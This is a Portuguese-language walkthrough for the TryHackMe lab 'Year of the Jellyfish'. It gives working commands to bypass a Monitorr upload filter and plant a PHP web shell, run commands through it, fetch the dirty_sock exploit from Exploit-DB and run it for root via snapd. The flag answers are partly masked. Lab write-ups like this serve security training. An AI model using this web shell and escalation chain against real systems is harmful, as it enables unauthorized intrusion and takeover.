# Year of the Jellyfish

[Abrir a sala no TryHackMe](https://tryhackme.com/room/yearofthejellyfish)

O desafio passa por enumeração de serviços, descoberta de um Monitorr vulnerável, contorno do filtro de upload e escalada local pela versão antiga do `snapd`. Substitua `<IP>` pelo endereço da Lab Machine. Uma Kali própria conectada à VPN conserva ferramentas e histórico, mas a AttackBox do TryHackMe também funciona.

## 1. Localizar o Monitorr

```bash
nmap -Pn -sT -sV -p 21,22,80,443,8000,8096,22222 <IP>
nmap -Pn -sT -sV --script ssl-cert -p 443 <IP>
```

O certificado HTTPS revela `robyns-petshop.thm` e os subdomínios `monitorr`, `beta` e `dev`. Consulte o Monitorr usando o nome virtual correto. `--resolve` associa esse nome ao IP da sala sem editar `/etc/hosts`; `-k` permite examinar o certificado próprio da VM:

```bash
curl -ksS --resolve monitorr.robyns-petshop.thm:443:<IP> \
  https://monitorr.robyns-petshop.thm/ | grep -i monitorr
curl -ksSi --resolve monitorr.robyns-petshop.thm:443:<IP> \
  https://monitorr.robyns-petshop.thm/assets/php/upload.php
```

A interface informa a versão `1.7.6m`; o segundo endereço é o endpoint de upload. Uma requisição sem arquivo retorna erros próprios do aplicativo, confirmando que o PHP está ativo.

## 2. Contornar a validação do upload

O upload verifica o cookie `isHuman=1`, rejeita nomes que contenham `php` e trata a extensão inicial como imagem. Um nome com dupla extensão `.jpg.phtml` passa pelos filtros e ainda é interpretado como PHP pelo servidor. Para um teste curto, crie o seguinte arquivo na Kali:

```bash
cat > jelly-probe.jpg.phtml <<'EOF'
GIF89a
<?php if(isset($_GET['cmd'])) { system($_GET['cmd']); } ?>
EOF
```

Envie-o com o cookie e confirme a mensagem de upload bem-sucedido:

```bash
curl -ksS --resolve monitorr.robyns-petshop.thm:443:<IP> \
  -b isHuman=1 \
  -F fileToUpload=@jelly-probe.jpg.phtml \
  https://monitorr.robyns-petshop.thm/assets/php/upload.php
```

O aplicativo coloca o arquivo em `/assets/data/usrimg/`. Execute um comando simples e procure `uid=33(www-data)` na resposta:

```bash
curl -ksSG --resolve monitorr.robyns-petshop.thm:443:<IP> \
  --data-urlencode cmd=id \
  https://monitorr.robyns-petshop.thm/assets/data/usrimg/jelly-probe.jpg.phtml
```

Leia a primeira flag pelo mesmo canal:

```bash
curl -ksSG --resolve monitorr.robyns-petshop.thm:443:<IP> \
  --data-urlencode 'cmd=cat /var/www/flag1.txt' \
  https://monitorr.robyns-petshop.thm/assets/data/usrimg/jelly-probe.jpg.phtml
```

## 3. Verificar a falha local do snapd

Use o canal de comando já confirmado para consultar a versão e o socket:

```bash
curl -ksSG --resolve monitorr.robyns-petshop.thm:443:<IP> \
  --data-urlencode 'cmd=snap version; ls -l /run/snapd.socket' \
  https://monitorr.robyns-petshop.thm/assets/data/usrimg/jelly-probe.jpg.phtml
```

A VM executa `snapd 2.32.5` e permite acesso ao socket. Na Kali, `searchsploit -p 46362` identifica a prova de conceito **dirty_sock v2**, que usa a API local do snapd para instalar um pacote de teste e criar uma conta com `sudo`. O código também pode ser obtido do Exploit-DB dentro da VM:

```bash
curl -ksSG --resolve monitorr.robyns-petshop.thm:443:<IP> \
  --data-urlencode 'cmd=curl -fsSL https://www.exploit-db.com/raw/46362 -o /tmp/dirtysock.py; wc -c /tmp/dirtysock.py' \
  https://monitorr.robyns-petshop.thm/assets/data/usrimg/jelly-probe.jpg.phtml
```

Confirme que o arquivo foi baixado antes de executá-lo na Lab Machine:

```bash
curl -ksSG --max-time 60 --resolve monitorr.robyns-petshop.thm:443:<IP> \
  --data-urlencode 'cmd=python3 /tmp/dirtysock.py' \
  https://monitorr.robyns-petshop.thm/assets/data/usrimg/jelly-probe.jpg.phtml
```

O script pode terminar antes de imprimir a mensagem final enquanto o snapd ainda instala o pacote. Verifique a mudança e a conta criada:

```bash
curl -ksSG --resolve monitorr.robyns-petshop.thm:443:<IP> \
  --data-urlencode 'cmd=snap changes; getent passwd dirty_sock; id dirty_sock' \
  https://monitorr.robyns-petshop.thm/assets/data/usrimg/jelly-probe.jpg.phtml
```

Quando a instalação estiver concluída, a conta aparecerá no grupo `sudo`. A prova de conceito indica sua credencial temporária no próprio terminal. Entre pelo serviço SSH real na porta `22222` (a porta 22 é uma distração), confirme a escalada e leia a flag:

```bash
ssh -p 22222 dirty_sock@<IP>
id
sudo id
sudo cat /root/root.txt
```

O `sudo id` deve mostrar `uid=0(root)`.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | Flag 1 | `THM{MjB...}` |
| 1 | 2 | Root Flag | `THM{YjM...}` |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.
